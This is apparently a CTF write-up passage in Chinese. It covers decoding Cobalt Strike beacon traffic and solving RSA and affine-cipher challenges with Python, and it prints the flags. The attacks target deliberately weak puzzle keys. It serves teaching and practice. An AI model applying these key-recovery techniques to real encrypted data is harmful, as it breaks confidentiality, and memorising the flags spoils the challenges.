![file](./images/29.webp)

虽然识别的准确率不太行，但至少raw里面还是能看出执行了个`type`命令去读flag文件的。

那么只要找到执行后返回的数据就行。

因为cs的beacon模式返回是搞个定时任务去延期查询的，所以往下翻翻应该就能找到发送的数据中有被编码的结果数据。

而这题正好就在下一条数据包，直接用最后一个脚本解码。

![file](./images/30.webp)

![file](./images/31.webp)

成功拿到flag。

> `flag{787fc697-8773-4669-84ad-94f714e7df09}`

## Crtpto

### RSA-1

这题的话，特征就`M = 2021 * m * 1001 * p` 这个比较怪，不过还算简单，明文里面带了因数p，那么就会造成密文c和n存在公因数p，所以取公一下p出了q也就出了，然后再把明文m重新除一下就完事。

```python
from gmpy2 import *
from Crypto.Util.number import long_to_bytes as l2b

n = 17365231154926348364478276872558492775911760603002394353723603461898405740234715001820111548600914907617003806652492391686710256274156677887101997175692277729648456087534987616743724646598234466094779540729413583826355145277980479040157075453694250572316638348121571218759769533738721506811175866990851972838466307594226293836934116659685215775643285465895317755892754473332034234495795936183610569571016400535362762699517686781602302045048532131426035260878979892169441059467623523060569285570577199236309888155833013721997933960457784653262076135561769838704166810384309655788983073376941843467117256002645962737847
e = 0x10001
c = 6944967108815437735428941286784119403138319713455732155925055928646536962597672941805831312130689338014913452081296400272862710447207265099750401657828165836013122848656839100854719965188680097375491193249127725599660383746827031803066026497989298856420216250206035068180963797454792151191071433645946245914916732637007117085199442894495667455544517483404006536607121480678688000420422281380539368519807162175099763891988648117937777951069899975260190018995834904541447562718307433906592021226666885638877020304005614450763081337082838608414756162253825697420493509914578546951634127502393647068722995363753321912676

p = gcd(n, c)
q = n / p
phi = (p-1)*(q-1)
d = invert(e, phi)
M = pow(c, d, n)
m = M / 2021 / 1001 / p
print l2b(m)
```

![file](./images/32.webp)

> `flag{Math_1s_1nterest1ng_hah}`

### [warmup]加密算法

这题的话，大致上就是搞类似于对称加密的自写加密协议，而且从映射`(a*addr+b) % m`来看可能是一一对应？所以先尝试搞个mapping出来，然后直接映射密文看看能不能搞出明文，结果一不小心直接出了...

```python
str1 = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ'
def decode(cipher_text, a, b, m):
    # 搞个密文到明文的映射
    mapping = {}
    for i in range(len(str1)):
        mapping[(a * i + b) % m] = i
    # 先看看映射结果咋样
    plain_text = ''
    for i in cipher_text:
        if i in str1:
            addr = str1.find(i)
            plain_text += str1[mapping[addr]]
        else:
            plain_text += i
    print(plain_text)

decode('aoxL{XaaHKP_tHgwpc_hN_ToXnnht}', 37,23,52)
```

![file](./images/33.webp)

> `flag{AffInE_CIpheR_iS_clAssiC}`

### RSA2-PLUS

这题拿到题目，先一眼看出是把flag分成了俩无关的小套娃，所以当成两个rsa题单独解。

第一部分的话，是个原题，祥云杯和国外哪个比赛都出现过，直接套用原题脚本就行。

```python
from gmpy2 import *
from Crypto.Util.number import GCD, inverse, long_to_bytes as l2b

def fermat_factorization(n):
    factor_list = []
    get_context().precision = 2048
    x = int(sqrt(n))
    # print(x)

    while True:
        x += 1
        y2 = x ** 2 - n
        if is_square(y2):
            # print('x = ',x)
            y2 = mpz(y2)
            get_context().precision = 2048
            y = int(sqrt(y2))
            factor_list.append([x+y, x-y])
        if len(factor_list) == 2:
            break
    return factor_list

n = 6348779979606280884589422188738902470575876294643492831465947360363568026280963989291591157710389629216109615274754718329987990551836115660879103234129921943824061416396264358110216047994331119920503431491509529604742468032906950984256964560405062345280120526771439940278606226153077959057882262745273394986607004406770035459301695806378598890589432538916219821477777021460189140081521779103226953544426441823244765828342973086422949017937701261348963541035128661464068769033772390320426795044617751909787914185985911277628404632533530390761257251552073493697518547350246993679844132297414094727147161169548160586911
e = 0x10001
c = 6201882078995455673376327652982610102807874783073703018551044780440620679217833227711395689114659144506630609087600915116940111002026241056808189658969089532597757995423694966667948250438579639890580690392400661711864264184444018345499567505424672090632235109624193289954785503512742400960515331371813467034511130432319427185134018830006918682733848618201088649690422818940385123599468595766345668931882249779415788129316594083269412221804774856038796248038700275509397599351533280014908894068141056694660319816046357462684688942519849441237878018480036145051967731081582598773076490918572392784684372694103015244826

factor_list = fermat_factorization(n)
[X1, Y1] = factor_list[0]
[X2, Y2] = factor_list[1]
assert X1 * Y1 == n
assert X2 * Y2 == n

p1 = GCD(X1, X2)
p2 = X1 / p1
q1 = GCD(Y1, Y2)
q2 = Y1 / q1

phi = (p1 - 1) * (q1 - 1) * (p2 - 1) * (q2 - 1)
d = inverse(e, phi)
flag1 = l2b(pow(c, d, n))
print flag1
```

![file](./images/34.webp)

得到前半段`flag{Euler_funct1ons`。

后半部分的话，给出了`p+q`和`p*q`，所以解方程呗。

但是用`sage`解的时候，不知道为啥解出了俩非整数。

所以就老老实实化简下方程用求根公式了。

```python
p2aq2 = 274773146761138462708137582309097386437793891793691383033856524303010811294101933454824485010521468914846151819876043508541879637544444256520741418495479393777132830985856522008561088410862815913292288683761657919121930016956916865849261153721097671315883469348972925757078089715102032241818526925988645578778
p2mq2 = 18514724270030962172566965941723224386374076294232652258701085781018776172843355920566035157331579524980108190739141959926523082142273672741849552475156278397131571360099018592018959785627785130126477982765210498547680367230723634424036009539347854344573537848628061468892166199866227984167843139793429682559241317072979374002912607549039431398267184818771503468116379618249319324788996321340764624593443106354104274472601170229835219638093242557547840060892527576940077162990069687019966946826210112318408269749294366586682732614372434218768720577917368726530200897558912687470088583774711767599580037663378929000217
n = 40588227045595304080360385041082238507044292731344465815296032905633525556943787610712651675460810768762763493579129831271018141591546207557410817432455139315527674932933085299277599173971912445226532235814580879585317211349524406424200622675880992390782025158621241499693400288031658194434641718026910652327933253877313106112861283314274635124734817398465059373562194694957841264834312640926278890386089611103714990646541470577351599526904458342660444968591197606820361364761648205241041444681145820799054413179462285509661124362074093583494932706249461954240408827087015525507173082129412234486228092002841868365895837463699200959915782767657258729794037776401995309244941171415842403617486719492483671490834562579225506831496881542530519595438932482796867853234159664409420977526102480385193101883785161080269573707156626838551506024455480650224305894501968583442346807126920740779780593650871645915149689424292912611578291912721896864772950410266629045542480009266574096080138709683466489568290569363478444349563498507530805502511051165160827192795520182720802422213364247355775222858214648603034743679187470844212529134374975737510982287957316878179964602394749601431823167982157434890459245394370728942790117156485268116758052636794417268680901420193002289035538753620555488506926366624641291881353268617130968991258983002165300186971963661666476600998389048880565199317280428349802824448329898502788492233381873026217202981921654673840142095839603360666049476100561268336225902504932800605464136192275593886736746497955270280541423593
c = 25591090168544821761746024178724660839590948190451329227481168576490717242294520739865602061082558759751196452117720647426598261568572440942370039702932821941366792140173428488344932203576334292648255551171274828821657097667106792872200082579319963310503721435500623146012954474613150848083425126987554594651797477741828655238243550266972216752593788734836373144363217639612492397228808215205862281278774096317615918854403992620720969173788151215489908812749179861803144937169587452008097008940710091361183942268245271154461872102813602754439939747566507116519362821255724179093051041994730856401493996771276172343313045755916751082693149885922105491818225012844519264933137622929024918619477538521533548551789739698933067212305578480416163609137189891797209277557411169643568540392303036719952140554435338851671440952865151077383220305295001632816442144022437763089133141886924265774247290306669825085862351732336395617276100374237159580759999593028756939354840677333467281632435767033150052439262501059299035212928041546259933118564251119588970009016873855478556588250138969938599988198494567241172399453741709840486953189764289118312870580993115636710724139809708256360212728127786394411676427828431569046279687481368215137561500777480380501551616577832499521295655237360184159889151837766353116185320317774645294201044772828099074917077896631909654671612557207653830344897644115936322128351494551004652981550758791285434809816872381900401440743578104582305215488888563166054568802145921399726673752722820646807494657299104190123945675647
e = 0x10001

get_context().precision=2048
p2 = int((p2aq2 + sqrt(p2aq2*p2aq2-p2mq2*4))/2)
q2 = int((p2aq2 - sqrt(p2aq2*p2aq2-p2mq2*4))/2)
assert is_prime(p2)
assert is_prime(q2)
assert p2+q2 == p2aq2
assert p2*q2 == p2mq2
assert p2*p2*q2*q2*q2 == n
```

这里需要注意的是p和q的值是可能需要互换的，因为后面又涉及到`p*p*q*q*q`，所以两个情况只有一种成立，所以上面断言了一下`n`防止解错情况了。

然后根据多项rsa的phi公式解出phi，就能当正常rsa题做了。

```python
phi = p2*p2*(p2-1)*q2*q2*q2*(q2-1)
d = invert(e, phi)
flag2 = l2b(pow(c, d, n))
print flag2
```

![file](./images/35.webp)

得到后半部分`_1s_very_interst1ng}`。

所以flag就出来了。

> `flag{Euler_funct1ons_1s_very_interst1ng}`

---

The End
